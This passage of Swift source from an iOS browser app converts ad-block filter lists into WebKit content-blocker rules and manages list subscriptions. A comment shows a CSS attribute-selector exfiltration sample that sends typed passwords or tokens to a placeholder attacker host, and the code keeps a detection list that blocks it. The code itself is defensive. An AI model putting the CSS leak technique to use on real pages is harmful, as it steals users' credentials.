              last != UInt8(ascii: "."), last != UInt8(ascii: "-") else { return false }
        var hasDot = false, hasLetter = false, previousDot = false
        for byte in bytes {
            switch byte {
            case UInt8(ascii: "a")...UInt8(ascii: "z"), UInt8(ascii: "A")...UInt8(ascii: "Z"), UInt8(ascii: "-"), UInt8(ascii: "_"):
                hasLetter = true; previousDot = false
            case UInt8(ascii: "0")...UInt8(ascii: "9"):
                previousDot = false
            case UInt8(ascii: "."):
                if previousDot { return false }
                hasDot = true; previousDot = true
            default:
                return false
            }
        }
        return hasDot && hasLetter // a bare IPv4 address isn't a host name
    }

    private static func isHostsAddress(_ token: String) -> Bool {
        if ["0.0.0.0", "127.0.0.1", "::1", "::", "0", "::0", "fe80::1%lo0", "ff02::1", "ff02::2"].contains(token) { return true }
        let parts = token.split(separator: ".")
        return parts.count == 4 && parts.allSatisfy { Int($0).map { (0...255).contains($0) } ?? false }
    }

    /// `(domains, selector)` for a cosmetic line, `.some(nil)` for an unsupported cosmetic variant (exceptions,
    /// procedural / scriptlet / HTML filters), or nil when the line isn't cosmetic at all.
    private static func cosmeticParts(_ line: String) -> (domains: String, selector: String)?? {
        guard line.utf8.contains(UInt8(ascii: "#")) else { return nil }
        for marker in ["#@#", "#?#", "#$#", "#%#", "#@?#", "#@$#", "#@%#"] where line.contains(marker) {
            let domains = line.components(separatedBy: marker)[0]
            if domains.allSatisfy(isDomainListCharacter) { return .some(nil) }
        }
        guard let range = line.range(of: "##") else { return nil }
        let domains = String(line[..<range.lowerBound])
        guard domains.allSatisfy(isDomainListCharacter) else { return nil }
        let selector = String(line[range.upperBound...]).trimmingCharacters(in: .whitespaces)
        if selector.hasPrefix("+js(") || selector.hasPrefix("^") { return .some(nil) }
        return (domains, selector)
    }

    private static func isDomainListCharacter(_ c: Character) -> Bool {
        (c.isASCII && (c.isLetter || c.isNumber)) || ".,-_~*".contains(c)
    }

    /// CSS that can make the browser fetch a URL (`url(`, `image-set(`, `-webkit-image-set(`, `@import`), matched
    /// case-insensitively. A custom list must never get to inject these: an attribute selector paired with a
    /// fetched resource (e.g. `input[value^="a"] { background: url(https://attacker/a) }`) leaks page data such as
    /// typed passwords or CSRF tokens one character at a time. WebKit's `css-display-none` only takes a selector, but
    /// selectors are spliced into a style sheet, so anything resembling these is rejected outright.
    static let cssExfiltrationTokens = ["url(", "image-set(", "-webkit-image-set(", "@import"]

    static func containsCSSExfiltrationVector(_ css: String) -> Bool {
        // Escapes (`u\72l(`, `\@import`) and comments (`ur/**/l(`) could hide a token: test the text as written
        // and with escapes decoded, comments and whitespace removed.
        let lower = css.lowercased()
        if cssExfiltrationTokens.contains(where: { lower.contains($0) }) { return true }
        let compact = unescapeCSS(lower.replacingOccurrences(of: #"/\*.*?\*/"#, with: "", options: .regularExpression))
            .lowercased()
            .filter { !$0.isWhitespace }
        return cssExfiltrationTokens.contains { compact.contains($0) }
    }

    /// Decodes CSS escapes: `\` + 1–6 hex digits (+ one optional space) → that code point; `\` + any other
    /// character → the character itself.
    private static func unescapeCSS(_ text: String) -> String {
        guard text.contains("\\") else { return text }
        var out = String.UnicodeScalarView()
        let scalars = Array(text.unicodeScalars)
        var i = 0
        while i < scalars.count {
            let c = scalars[i]
            guard c == "\\", i + 1 < scalars.count else { out.append(c); i += 1; continue }
            var j = i + 1
            var hex = ""
            while j < scalars.count, hex.count < 6, scalars[j].properties.isASCIIHexDigit {
                hex.unicodeScalars.append(scalars[j]); j += 1
            }
            if hex.isEmpty {
                out.append(scalars[i + 1]); i += 2; continue
            }
            if j < scalars.count, scalars[j] == " " { j += 1 }
            if let value = UInt32(hex, radix: 16), let scalar = Unicode.Scalar(value) { out.append(scalar) }
            i = j
        }
        return String(out)
    }

    private static func selectorIsSupported(_ selector: String) -> Bool {
        guard !selector.isEmpty, selector.count <= 1000, selector.allSatisfy(\.isASCII),
              !selector.contains("{"), !selector.contains("}"),
              !containsCSSExfiltrationVector(selector) else { return false }
        let lower = selector.lowercased()
        return !unsupportedSelectorTokens.contains { lower.contains($0) }
    }

    /// Splits `a.com,~b.com` into a WebKit domain scope. Mixed include / exclude lists keep only the includes
    /// (WebKit can't combine `if-domain` and `unless-domain`). Returns nil for an unusable list.
    private static func domainScope(_ spec: String, separator: Character) -> (key: String, field: String?, domains: [String])? {
        let entries = spec.split(separator: separator).map { $0.trimmingCharacters(in: .whitespaces).lowercased() }.filter { !$0.isEmpty }
        if entries.isEmpty { return ("", nil, []) }
        var include: [String] = [], exclude: [String] = []
        for entry in entries {
            var domain = entry
            let negated = domain.hasPrefix("~")
            if negated { domain.removeFirst() }
            if domain.hasPrefix("*.") { domain.removeFirst(2) }
            guard isDomain(domain) else { continue } // `example.*` entity filters can't be expressed
            if negated { exclude.append("*" + domain) } else { include.append("*" + domain) }
        }
        if !include.isEmpty { return ("if:" + include.joined(separator: ","), "if-domain", include) }
        if !exclude.isEmpty { return ("unless:" + exclude.joined(separator: ","), "unless-domain", exclude) }
        return nil
    }

    private static func domainScopeFromKey(_ key: String) -> (field: String?, domains: [String]) {
        if key.hasPrefix("if:") { return ("if-domain", key.dropFirst(3).split(separator: ",").map(String.init)) }
        if key.hasPrefix("unless:") { return ("unless-domain", key.dropFirst(7).split(separator: ",").map(String.init)) }
        return (nil, [])
    }

    private struct NetworkRule {
        var json: [String: Any]
        var dedupeKey: String
        var isPlainHost: Bool
        var host: String?
    }

    /// Converts an ABP network filter (without its `@@` prefix) into a WebKit rule, or nil if it can't be expressed.
    private static func networkRule(_ line: String, isException: Bool) -> NetworkRule? {
        var pattern = line
        var options: [String] = []
        if let dollar = line.lastIndex(of: "$"), !(line.hasPrefix("/") && line.hasSuffix("/")) {
            let optionText = String(line[line.index(after: dollar)...])
            if !optionText.isEmpty, !optionText.contains("/") || optionText.contains("domain=") {
                pattern = String(line[..<dollar])
                options = optionText.split(separator: ",").map(String.init)
            }
        }

        var loadType: String?
        var types = Set<String>(), negatedTypes = Set<String>()
        var scope: (key: String, field: String?, domains: [String])?
        var caseSensitive = false
        var documentException = false
        var childFrameOnly = false
        for option in options {
            let lower = option.lowercased()
            let negated = lower.hasPrefix("~")
            let bare = negated ? String(lower.dropFirst()) : lower
            switch lower {
            case "third-party", "3p", "~first-party", "~1p": loadType = "third-party"; continue
            case "~third-party", "first-party", "1p", "~3p", "strict1p": loadType = "first-party"; continue
            case "match-case": caseSensitive = true; continue
            default: break
            }
            if lower.hasPrefix("domain=") || lower.hasPrefix("from=") {
                // Malformed values (`$domain=`, `$domain=|`, whitespace) must be rejected: accepting them would
                // drop the site scope and turn the filter into a site-wide rule.
                let parts = option.split(separator: "=", maxSplits: 1, omittingEmptySubsequences: false)
                guard parts.count == 2 else { return nil }
                let spec = String(parts[1])
                guard !spec.trimmingCharacters(in: .whitespaces).isEmpty,
                      let parsed = domainScope(spec, separator: "|"), parsed.field != nil else { return nil }
                scope = parsed
            } else if isException, bare == "document" || bare == "doc" {
                documentException = true
            } else if let mapped = resourceTypes[bare] {
                if bare == "subdocument" || bare == "frame" { childFrameOnly = !negated }
                if negated { negatedTypes.formUnion(mapped) } else { types.formUnion(mapped) }
            } else if ignoredOptions.contains(lower) {
                continue
            } else {
                return nil // csp, redirect, removeparam, badfilter, … change requests rather than block them
            }
        }

        var trigger: [String: Any] = [:]
        var plainHost: String?
        if documentException {
            // `@@||example.com^$document`: everything on that site is allowed.
            guard let host = hostOnly(pattern) else { return nil }
            trigger = ["url-filter": ".*", "if-domain": ["*" + host]]
            return NetworkRule(json: ["trigger": trigger, "action": ["type": "ignore-previous-rules"]],
                               dedupeKey: "doc:" + host, isPlainHost: false, host: host)
        }

        guard let regex = urlFilter(pattern) else { return nil }
        trigger["url-filter"] = regex
        if caseSensitive { trigger["url-filter-is-case-sensitive"] = true }
        if let loadType { trigger["load-type"] = [loadType] }
        if !types.isEmpty {
            trigger["resource-type"] = allTypes.filter { types.contains($0) }
        } else if !negatedTypes.isEmpty {
            let remaining = allTypes.filter { !negatedTypes.contains($0) }
            guard !remaining.isEmpty else { return nil }
            trigger["resource-type"] = remaining
        }
        if childFrameOnly, types == ["document"] { trigger["load-context"] = ["child-frame"] }
        if let scope, let field = scope.field { trigger[field] = scope.domains }
        // A filter that would match every request on every site is never what a user wants.
        if regex == ".*" && scope?.field == nil && types.isEmpty { return nil }
        if options.isEmpty { plainHost = hostOnly(pattern) }

        let action: [String: Any] = ["type": isException ? "ignore-previous-rules" : "block"]
        let key = regex + "|" + options.joined(separator: ",")
        return NetworkRule(json: ["trigger": trigger, "action": action], dedupeKey: key,
                           isPlainHost: plainHost != nil, host: plainHost)
    }

    /// `example.com` for `||example.com^` / `||example.com`, else nil.
    private static func hostOnly(_ pattern: String) -> String? {
        guard pattern.hasPrefix("||") else { return nil }
        var host = String(pattern.dropFirst(2)).lowercased()
        if host.hasSuffix("|") { host.removeLast() }
        if host.hasSuffix("^") { host.removeLast() }
        return isDomain(host) ? host : nil
    }

    /// Converts an ABP pattern into a WebKit url-filter regex (same rules as `pattern_to_regex` in the build script).
    static func urlFilter(_ pattern: String) -> String? {
        if pattern.isEmpty || pattern == "*" { return ".*" }
        guard pattern.allSatisfy(\.isASCII) else { return nil }
        if pattern.count > 2, pattern.hasPrefix("/"), pattern.hasSuffix("/") { return nil } // regex filters
        if pattern.contains(where: { "{}[]\\".contains($0) }) { return nil }
        var out = ""
        var body = Substring(pattern)
        if body.hasPrefix("||") {
            out = hostPrefix
            body = body.dropFirst(2)
        } else if body.hasPrefix("|") {
            out = "^"
            body = body.dropFirst()
        }
        let endAnchor = body.hasSuffix("|") && !body.hasSuffix("||")
        if endAnchor { body = body.dropLast() }
        guard !body.contains("|") else { return nil }
        let chars = Array(body)
        for (index, c) in chars.enumerated() {
            if c == "*" {
                out += ".*"
            } else if c == "^" {
                out += index == chars.count - 1 ? "([/:?&=].*)?$" : "[/:?&=]"
            } else if regexSpecial.contains(c) {
                out += "\\" + String(c)
            } else {
                out += c.lowercased()
            }
        }
        if endAnchor, !out.hasSuffix("$") { out += "$" }
        while out.hasPrefix(".*") { out.removeFirst(2) }
        while out.hasSuffix(".*") && !out.hasSuffix("\\.*") { out.removeLast(2) }
        if out.isEmpty || out == "^" || out.replacingOccurrences(of: ".*", with: "").count < 3 { return nil }
        return out
    }
}

// END CustomBlocklistConverter

// MARK: - Custom blocklists

/// A filter list the user subscribed to by URL (Settings > Privacy > Custom Blocklists).
struct CustomBlocklistSubscription: Codable, Identifiable, Equatable, Sendable {
    var id = UUID()
    var url: String
    var title: String
    var isEnabled = true
    var lastUpdated: Date?
    /// WebKit rules this list converted to on its last update.
    var ruleCount = 0
    var lastError: String?
}

/// A stronger third-party list offered as a 1-tap toggle in Settings > Privacy > Custom Blocklists
/// ("Recommended Stronger Lists"). Off by default: nothing is downloaded until the user switches one on.
struct RecommendedBlocklist: Identifiable, Hashable, Sendable {
    let title: String
    let url: String
    let summary: String
    var id: String { url }

    static let all: [RecommendedBlocklist] = [
        RecommendedBlocklist(
            title: "AdGuard Mobile Ads",
            url: "https://filters.adtidy.org/extension/safari/filters/11.txt",
            summary: String(localized: "Extra ad networks and in-app style ads found on mobile sites.")
        ),
        RecommendedBlocklist(
            title: "AdGuard Tracking Protection",
            url: "https://filters.adtidy.org/extension/safari/filters/3.txt",
            summary: String(localized: "A very large tracker & analytics list (counters, beacons, fingerprinting scripts).")
        ),
        RecommendedBlocklist(
            title: "uBlock Origin Filters",
            url: "https://ublockorigin.github.io/uAssets/filters/filters.txt",
            summary: String(localized: "uBlock Origin's own ad, pop-up and anti-adblock fixes.")
        ),
        RecommendedBlocklist(
            title: "OISD Small",
            url: "https://small.oisd.nl/abp",
            summary: String(localized: "A curated domain blocklist of ads, trackers and malware with very few false positives.")
        ),
        RecommendedBlocklist(
            title: "HaGeZi Pro++ Mini",
            url: "https://raw.githubusercontent.com/hagezi/dns-blocklists/main/adblock/pro.plus.mini.txt",
            summary: String(localized: "An aggressive domain blocklist of ads, trackers, telemetry and affiliate links (compact edition).")
        ),
        RecommendedBlocklist(
            title: "Privacy Essentials",
            url: "https://raw.githubusercontent.com/yokoffing/filterlists/main/privacy_essentials.txt",
            summary: String(localized: "Fills the tracking gaps the big lists miss: analytics, session recorders and fingerprinting endpoints.")
        ),
        RecommendedBlocklist(
            title: "Fanboy's Annoyance",
            url: "https://easylist.to/easylist/fanboy-annoyance.txt",
            summary: String(localized: "Cookie notices, social widgets, newsletter pop-ups and other in-page clutter.")
        ),
    ]

    static let urls = Set(all.map(\.url))
}

/// Owns the user's custom blocklists (URL subscriptions + hand-written rules), converts them with
/// `CustomBlocklistConverter`, and compiles the result into one store list, `com.alzaden.prisim.custom`.
/// `ContentBlockerManager` attaches that list next to the bundled ones (respecting the per-site switch).
@MainActor
final class CustomBlocklistManager: ObservableObject {
    static let identifier = "com.alzaden.prisim.custom"
    private static let subscriptionsKey = "ag_customBlocklistSubscriptions"
    private static let customRulesEnabledKey = "ag_customRulesEnabled"
    private static let statusKey = "ag_customBlocklistStatus"
    private static let autoUpdateKey = "ag_customBlocklistAutoUpdate"
    /// Subscribed lists are downloaded again at most this often (checked on launch and when the app comes back).
    static var autoUpdateInterval: TimeInterval {
        #if DEBUG
        // `-AGAutoUpdateIntervalSeconds <n>`: shortens the interval (verification of the auto-update in the simulator).
        let override = UserDefaults.standard.double(forKey: "AGAutoUpdateIntervalSeconds")
        if override > 0 { return override }
        #endif
        return 48 * 3600
    }
    /// A failed automatic update isn't retried for this long (the 48 h clock only restarts on success).
    private static var autoUpdateRetryInterval: TimeInterval { min(6 * 3600, autoUpdateInterval) }
    /// Downloads larger than this are refused (the biggest public lists are ~10 MB).
    nonisolated private static let maxDownloadBytes = 40 * 1024 * 1024
    private static let logger = Logger(subsystem: "com.alzaden.prisim", category: "CustomBlocklists")

    struct Status: Codable, Equatable {
        var ruleCount = 0
        var truncated = 0
        var customRuleCount = 0
        var skippedLines = 0
        var error: String?
        var compiledAt: Date?
    }

    @Published private(set) var subscriptions: [CustomBlocklistSubscription]
    @Published var customRulesEnabled: Bool {
        didSet {
            guard customRulesEnabled != oldValue else { return }
            UserDefaults.standard.set(customRulesEnabled, forKey: Self.customRulesEnabledKey)
            scheduleCompile()
        }
    }
    @Published private(set) var customRulesText: String
    /// Settings > Privacy > Custom Blocklists > Auto-Update Subscribed Lists. On by default.
    @Published var autoUpdateEnabled: Bool {
        didSet {
            guard autoUpdateEnabled != oldValue else { return }
            UserDefaults.standard.set(autoUpdateEnabled, forKey: Self.autoUpdateKey)
            if autoUpdateEnabled { autoUpdateIfNeeded() }
        }
    }
    /// Recommended lists whose first download is in progress.
    @Published private(set) var subscribingURLs = Set<String>()
    /// Last download error per Recommended list URL. Kept here (not in the settings view) so a failure that lands
    /// after the user leaves Custom Blocklists is still shown when they come back.
    @Published private(set) var recommendedErrors: [String: String] = [:]
    @Published private(set) var updatingIDs = Set<UUID>()
    @Published private(set) var isCompiling = false
    @Published private(set) var status: Status

    /// The compiled list, or nil when no custom source is enabled.
    private(set) var ruleList: WKContentRuleList?
    /// Called with the previous and the new list whenever the compiled list changes.
    var onRuleListChanged: ((_ old: WKContentRuleList?, _ new: WKContentRuleList?) -> Void)?
    /// The launch-time store lookup (awaited by `ContentBlockerManager.prepareAndApply`).
    private(set) var loadTask: Task<Void, Never>?
    private var compileTask: Task<Void, Never>?
    private var compileGeneration = 0
    private var customRulesWriteTask: Task<Void, Never>?
    private var customRulesWriteGeneration = 0
    private var autoUpdateTask: Task<Void, Never>?
    private var lastAutoUpdateAttempt: [UUID: Date] = [:]
    private var foregroundObserver: NSObjectProtocol?

    init() {
        let defaults = UserDefaults.standard
        if let data = defaults.data(forKey: Self.subscriptionsKey),
           let saved = try? JSONDecoder().decode([CustomBlocklistSubscription].self, from: data) {
            subscriptions = saved
        } else {
            subscriptions = []
        }
        customRulesEnabled = defaults.object(forKey: Self.customRulesEnabledKey) as? Bool ?? true
        autoUpdateEnabled = defaults.object(forKey: Self.autoUpdateKey) as? Bool ?? true
        // Read by `loadSavedCustomRulesAndCachedList()` off the main thread (large rule sets used to block launch).
        customRulesText = ""
        if let data = defaults.data(forKey: Self.statusKey), let saved = try? JSONDecoder().decode(Status.self, from: data) {
            status = saved
        } else {
            status = Status()
        }
        #if DEBUG
        // `-AGCustomRulesDemo YES`: seeds sample rules (verification of the converter + compile in the simulator).
        if defaults.bool(forKey: "AGCustomRulesDemo") {
            customRulesText = """
            ! Prisim custom rules demo
            ||doubleclick.net^
            0.0.0.0 ads.example.com
            127.0.0.1 tracker.example.org
            ||example.com/ads/*$script,third-party
            @@||allowed.example.com^
            example.com##.ad-banner
            ###sponsored
            """
            try? Self.write(customRulesText, to: Self.customRulesURL)
        }
        // `-AGSubscribeBlocklist <url>`: subscribes on launch (end-to-end download + convert + compile check).
        if let url = defaults.string(forKey: "AGSubscribeBlocklist"), !url.isEmpty {
            Task { [weak self] in
                do { try await self?.subscribe(to: url) } catch {
                    Self.logger.error("Debug subscribe failed: \(error.localizedDescription, privacy: .public)")
                }
            }
        }
        #endif
        loadTask = Task { [weak self] in await self?.loadSavedCustomRulesAndCachedList() }
        // Auto-update: on launch (after the launch work settles) and every time the app returns to the foreground.
        foregroundObserver = NotificationCenter.default.addObserver(
            forName: UIApplication.willEnterForegroundNotification, object: nil, queue: .main
        ) { [weak self] _ in
            Task { @MainActor in self?.autoUpdateIfNeeded() }
        }
        Task { [weak self] in
            try? await Task.sleep(nanoseconds: 8_000_000_000)
            self?.autoUpdateIfNeeded()
        }
    }

    // MARK: Auto-update

    /// Re-downloads every enabled URL subscription whose last successful update is older than 48 hours, then
    /// recompiles once. Downloads go through `PrivacyNetwork.session` (URLSession works off the main thread) and
    /// conversion runs in a detached task, so this never blocks the UI. Cheap no-op when nothing is due.
    func autoUpdateIfNeeded(now: Date = Date()) {
        guard autoUpdateEnabled, autoUpdateTask == nil else { return }
        let due = subscriptions.filter { subscription in
            guard subscription.isEnabled, !Self.isLocalImport(subscription), !updatingIDs.contains(subscription.id) else {
                return false
            }
            if let attempt = lastAutoUpdateAttempt[subscription.id],
               now.timeIntervalSince(attempt) < Self.autoUpdateRetryInterval { return false }
            guard let updated = subscription.lastUpdated else { return true }
            return now.timeIntervalSince(updated) >= Self.autoUpdateInterval
        }
        guard !due.isEmpty else { return }
        for subscription in due { lastAutoUpdateAttempt[subscription.id] = now }
        Self.logger.info("Auto-updating \(due.count) custom list(s)")
        DiagnosticsManager.shared.record("Auto-updating \(due.count) custom list(s)", category: "CustomBlocklists")
        autoUpdateTask = Task(priority: .utility) { [weak self] in
            guard let self else { return }
            var updated = 0
            for subscription in due {
                if await self.update(subscription.id, recompile: false) == nil { updated += 1 }
            }
            if updated > 0 { self.scheduleCompile(immediately: true) }
            self.autoUpdateTask = nil
        }
    }

    // MARK: Recommended lists

    func subscription(forURL url: String) -> CustomBlocklistSubscription? {
        subscriptions.first { $0.url == url }
    }

    func isRecommendedListOn(_ list: RecommendedBlocklist) -> Bool {
        subscription(forURL: list.url)?.isEnabled == true || subscribingURLs.contains(list.url)
    }

    /// 1-tap toggle: on subscribes (first download now, then the 48 h auto-update keeps it fresh); off unsubscribes
    /// and deletes the downloaded copy so it costs nothing.
    func setRecommendedList(_ list: RecommendedBlocklist, enabled: Bool) async throws {
        recommendedErrors[list.url] = nil
        if enabled {
            if let existing = subscription(forURL: list.url) {
                setEnabled(true, for: existing.id)
                return
            }
            guard !subscribingURLs.contains(list.url) else { return }
            subscribingURLs.insert(list.url)
            defer { subscribingURLs.remove(list.url) }
            do {
                try await subscribe(to: list.url, title: list.title)
            } catch {
                recommendedErrors[list.url] = error.localizedDescription
                throw error
            }
        } else if let existing = subscription(forURL: list.url) {
            remove(existing.id)
        }
    }

    var hasEnabledSources: Bool {
        subscriptions.contains { $0.isEnabled } || (customRulesEnabled && !customRulesText.trimmingCharacters(in: .whitespacesAndNewlines).isEmpty)
    }

    var customRuleLineCount: Int {
        customRulesText.split(whereSeparator: \.isNewline).filter {
            let line = $0.trimmingCharacters(in: .whitespaces)
            return !line.isEmpty && !line.hasPrefix("!") && !(line.hasPrefix("#") && !line.hasPrefix("##"))
        }.count
    }

    // MARK: Storage

    private static var directory: URL {
        let base = FileManager.default.urls(for: .applicationSupportDirectory, in: .userDomainMask)[0]
        return base.appendingPathComponent("Prisim/CustomBlocklists", isDirectory: true)
    }

    private static var customRulesURL: URL { directory.appendingPathComponent("custom_rules.txt") }

    nonisolated private static func fileURL(for id: UUID) -> URL {
        let base = FileManager.default.urls(for: .applicationSupportDirectory, in: .userDomainMask)[0]
        return base.appendingPathComponent("Prisim/CustomBlocklists/\(id.uuidString).txt")
    }

    nonisolated private static func write(_ text: String, to url: URL) throws {
        try FileManager.default.createDirectory(at: url.deletingLastPathComponent(), withIntermediateDirectories: true)
        try text.write(to: url, atomically: true, encoding: .utf8)
    }

    private func saveSubscriptions() {
        if let data = try? JSONEncoder().encode(subscriptions) {
            UserDefaults.standard.set(data, forKey: Self.subscriptionsKey)
        }
    }

    private func saveStatus() {
        if let data = try? JSONEncoder().encode(status) {
            UserDefaults.standard.set(data, forKey: Self.statusKey)
        }
    }

    // MARK: Subscriptions

    enum SubscriptionError: LocalizedError {
        case invalidURL, duplicate, httpStatus(Int), tooLarge, notText, empty

        var errorDescription: String? {
            switch self {
            case .invalidURL:
                return String(localized: "Enter an https:// list URL. Plain http:// is allowed only for localhost or a private LAN address.")
            case .duplicate: return String(localized: "You're already subscribed to this list.")
            case .httpStatus(let code): return String(localized: "The server responded with HTTP \(code).")
            case .tooLarge: return String(localized: "The list is larger than 40 MB.")
            case .notText: return String(localized: "The file isn't a text filter list.")
            case .empty: return String(localized: "The list has no rules Prisim can use.")
            }
        }
    }

    /// `https://` is required (App Transport Security), except plain `http://` to localhost or a private-LAN
    /// host, which ATS allows through `NSAllowsLocalNetworking`.
    static func isAllowedSubscriptionURL(_ url: URL) -> Bool {
        guard let scheme = url.scheme?.lowercased(), let host = url.host?.lowercased(), !host.isEmpty else {
            return false
        }
        if scheme == "https" { return true }
        guard scheme == "http" else { return false }
        return isLocalOrPrivateHost(host)
    }

    private static func isLocalOrPrivateHost(_ host: String) -> Bool {
        let name = host.hasSuffix(".") ? String(host.dropLast()) : host
        if name == "localhost" || name.hasSuffix(".localhost") || name.hasSuffix(".local") { return true }
        let parts = name.split(separator: ".", omittingEmptySubsequences: false)
        if parts.count == 4, let a = UInt8(parts[0]), let b = UInt8(parts[1]),
           UInt8(parts[2]) != nil, UInt8(parts[3]) != nil {
            return a == 127 || a == 10
                || (a == 172 && (16...31).contains(b))
                || (a == 192 && b == 168)
                || (a == 169 && b == 254)
        }
        let ipv6 = name.hasPrefix("[") && name.hasSuffix("]") ? String(name.dropFirst().dropLast()) : name
        guard ipv6.contains(":") else { return false }
        let lower = ipv6.lowercased()
        if lower == "::1" || lower == "0:0:0:0:0:0:0:1" { return true }
        let firstHextet = lower.split(separator: ":", omittingEmptySubsequences: true).first.map(String.init) ?? ""
        guard let first = UInt16(firstHextet, radix: 16) else { return false }
        // Unique-local (fc00::/7) and link-local (fe80::/10).
        return first & 0xfe00 == 0xfc00 || first & 0xffc0 == 0xfe80
    }

    /// Adds a subscription and downloads it right away.
    func subscribe(to urlString: String, title: String? = nil) async throws {
        let trimmed = urlString.trimmingCharacters(in: .whitespacesAndNewlines)
        guard let url = URL(string: trimmed), Self.isAllowedSubscriptionURL(url) else {
            throw SubscriptionError.invalidURL
        }
        guard !subscriptions.contains(where: { $0.url == url.absoluteString }) else { throw SubscriptionError.duplicate }
        let subscription = CustomBlocklistSubscription(url: url.absoluteString, title: title ?? url.host ?? url.absoluteString)
        subscriptions.append(subscription)
        saveSubscriptions()
        if let error = await update(subscription.id) {
            remove(subscription.id)
            throw error
        }
    }

    /// Downloads one list again (via `PrivacyNetwork.session`) and recompiles. Returns the error, if any.
    @discardableResult
    func update(_ id: UUID, recompile: Bool = true) async -> Error? {
        guard let subscription = subscriptions.first(where: { $0.id == id }),
              !updatingIDs.contains(id) else { return nil }
        guard let url = URL(string: subscription.url), Self.isAllowedSubscriptionURL(url) else {
            let error = SubscriptionError.invalidURL
            mutate(id) { $0.lastError = error.localizedDescription }
            DiagnosticsManager.shared.recordError(
                "Custom list update failed: \(error.localizedDescription)", category: "CustomBlocklists"
            )
            return error
        }
        updatingIDs.insert(id)
        defer { updatingIDs.remove(id) }
        do {
            var request = URLRequest(url: url, timeoutInterval: 60)
            request.setValue("text/plain, */*", forHTTPHeaderField: "Accept")
            // Download to a temporary file first: the server's Content-Length and the real file size are checked
            // against the 40 MB cap before the list is read into memory.
            let (tempURL, response) = try await PrivacyNetwork.session.download(for: request)
            defer { try? FileManager.default.removeItem(at: tempURL) }
            if let http = response as? HTTPURLResponse {
                if !(200..<300).contains(http.statusCode) { throw SubscriptionError.httpStatus(http.statusCode) }
                if http.expectedContentLength > Int64(Self.maxDownloadBytes) { throw SubscriptionError.tooLarge }
            }
            let fileURL = Self.fileURL(for: id)
            let maxBytes = Self.maxDownloadBytes
            let converted = try await Task.detached(priority: .userInitiated) { () -> (count: Int, title: String?) in
                let size = (try? tempURL.resourceValues(forKeys: [.fileSizeKey]).fileSize) ?? 0
                guard size <= maxBytes else { throw SubscriptionError.tooLarge }
                let data = try Data(contentsOf: tempURL)
                guard data.count <= maxBytes else { throw SubscriptionError.tooLarge }
                guard let text = String(data: data, encoding: .utf8) ?? String(data: data, encoding: .isoLatin1),
                      !text.contains("\0") else { throw SubscriptionError.notText }
                let output = CustomBlocklistConverter.convert(text)
                guard output.count > 0 else { throw SubscriptionError.empty }
                try Self.write(text, to: fileURL)
                return (output.count, Self.listTitle(in: text))
            }.value
            mutate(id) {
                $0.ruleCount = converted.count
                $0.lastUpdated = Date()
                $0.lastError = nil
                if let title = converted.title, !RecommendedBlocklist.urls.contains($0.url) { $0.title = title }
            }
            if recompile { scheduleCompile() }
            Self.logger.info("Updated custom list \(url.host ?? "", privacy: .private): \(converted.count) rules")
            DiagnosticsManager.shared.record(
                "Custom list updated: \(converted.count) rules", category: "CustomBlocklists"
            )
            return nil
        } catch {
            mutate(id) { $0.lastError = error.localizedDescription }
            Self.logger.error("Custom list update failed: \(error.localizedDescription, privacy: .public)")
            DiagnosticsManager.shared.recordError("Custom list update failed: \(error.localizedDescription)", category: "CustomBlocklists")
            return error
        }
    }

    func updateAll() async {
        await withTaskGroup(of: Void.self) { group in
            for subscription in subscriptions {
                group.addTask { await self.update(subscription.id, recompile: false) }
            }
        }
        scheduleCompile(immediately: true)
    }

    func setEnabled(_ enabled: Bool, for id: UUID) {
        mutate(id) { $0.isEnabled = enabled }
        scheduleCompile()
    }

    func remove(_ id: UUID) {
        subscriptions.removeAll { $0.id == id }
        saveSubscriptions()
        try? FileManager.default.removeItem(at: Self.fileURL(for: id))
        scheduleCompile()
    }

    private func mutate(_ id: UUID, _ change: (inout CustomBlocklistSubscription) -> Void) {
        guard let index = subscriptions.firstIndex(where: { $0.id == id }) else { return }
        change(&subscriptions[index])
        saveSubscriptions()
    }

    /// `! Title: …` from an ABP header (or `# Title: …` in hosts files).
    nonisolated static func listTitle(in text: String) -> String? {
        for line in text.split(whereSeparator: \.isNewline).prefix(40) {
            let trimmed = line.trimmingCharacters(in: .whitespaces)
            for prefix in ["! Title:", "# Title:", "#Title:", "!Title:"] where trimmed.hasPrefix(prefix) {
                let title = trimmed.dropFirst(prefix.count).trimmingCharacters(in: .whitespaces)
                if !title.isEmpty { return String(title.prefix(60)) }
            }
        }
        return nil
    }

    // MARK: Custom rules

    func setCustomRules(_ text: String) {
        guard text != customRulesText else { return }
        customRulesText = text
        customRulesWriteGeneration += 1
        let generation = customRulesWriteGeneration
        let url = Self.customRulesURL
        let previous = customRulesWriteTask
        previous?.cancel()
        // Serialize writes off the main thread; the generation check stops a superseded write from landing.
        customRulesWriteTask = Task { @MainActor [weak self] in
            if let previous { await previous.value }
            guard !Task.isCancelled, let self, generation == self.customRulesWriteGeneration else { return }
            await Task.detached(priority: .utility) { try? Self.write(text, to: url) }.value
            if generation == self.customRulesWriteGeneration { self.customRulesWriteTask = nil }
        }
        scheduleCompile(immediately: true)
    }

    /// Imports a `.txt` / `.json` file: filter-list text is appended to the custom rules; a raw WebKit content-blocker
    /// JSON array is kept as an imported list of its own (shown with the subscriptions) and passed through unchanged.
    func importRules(from url: URL) async throws {
        let accessing = url.startAccessingSecurityScopedResource()
        defer { if accessing { url.stopAccessingSecurityScopedResource() } }
        let maxBytes = Self.maxDownloadBytes
        let imported = try await Task.detached(priority: .userInitiated) { () -> (text: String, isRawWebKit: Bool, ruleCount: Int) in
            // Check the file size before reading it, so an oversized import is refused without buffering it.
            let size = (try? url.resourceValues(forKeys: [.fileSizeKey]).fileSize) ?? 0
            guard size <= maxBytes else { throw SubscriptionError.tooLarge }
            let data = try Data(contentsOf: url)
            guard data.count <= maxBytes else { throw SubscriptionError.tooLarge }
            guard let text = String(data: data, encoding: .utf8) ?? String(data: data, encoding: .isoLatin1) else {
                throw SubscriptionError.notText
            }
            let trimmed = text.trimmingCharacters(in: .whitespacesAndNewlines)
            if trimmed.hasPrefix("["), CustomBlocklistConverter.rawWebKitRules(trimmed) != nil {
                // Raw WebKit JSON: keep it as an imported list of its own so it's passed through unchanged.
                return (trimmed, true, CustomBlocklistConverter.convert(trimmed).count)
            }
            return (text, false, 0)
        }.value
        if imported.isRawWebKit {
            let subscriptionID = UUID()
            let fileURL = Self.fileURL(for: subscriptionID)
            try await Task.detached(priority: .utility) { try Self.write(imported.text, to: fileURL) }.value
            subscriptions.append(CustomBlocklistSubscription(
                id: subscriptionID, url: "file://" + url.lastPathComponent, title: url.lastPathComponent,
